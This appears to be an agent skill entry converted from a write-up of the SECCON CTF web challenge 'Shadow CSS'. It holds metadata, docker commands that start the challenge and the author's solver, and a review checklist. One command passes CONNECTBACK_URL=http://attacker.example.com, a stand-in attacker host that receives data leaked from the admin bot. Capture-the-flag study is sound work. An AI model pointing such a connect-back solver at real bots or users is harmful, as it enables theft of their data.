---
id: challenge-shadow-css-fb25d4
name: Shadow CSS
description: Shadow DOM is not a security boundary, but a fun CTF toy :) Challenge: http://shadow-css.{int,dom}.seccon.games:3000 Admin bot: http://shadow-css.{int,dom}.seccon.games:1337
category: web
triggers: [shadow css, general, my ctf challenges, shadow, css]
tools: [docker]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-e3ce6f13ca1c
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Shadow CSS

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-my-ctf-challenges-e3ce6f13ca1c.json` (`TECH-572D44AA90E3623F`)
**Source validation:** `imported`

## When to use

- Shadow CSS
- general
- My CTF Challenges

## Steps

### 1. Usage

Launch a challenge server: Run the author's solver:

```bash
cd challenge
docker compose up
```

### 2. Usage (command 2)

Launch a challenge server: Run the author's solver:

```bash
docker run -it --rm \
    -e BOT_BASE_URL=http://localhost:1337 \
    -e CONNECTBACK_URL=http://attacker.example.com \
    -p 8080:8080 --network=host \
    (docker build -q ./solution)
```

## Placeholders to review

`BOT_BASE_URL`, `CONNECTBACK_URL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
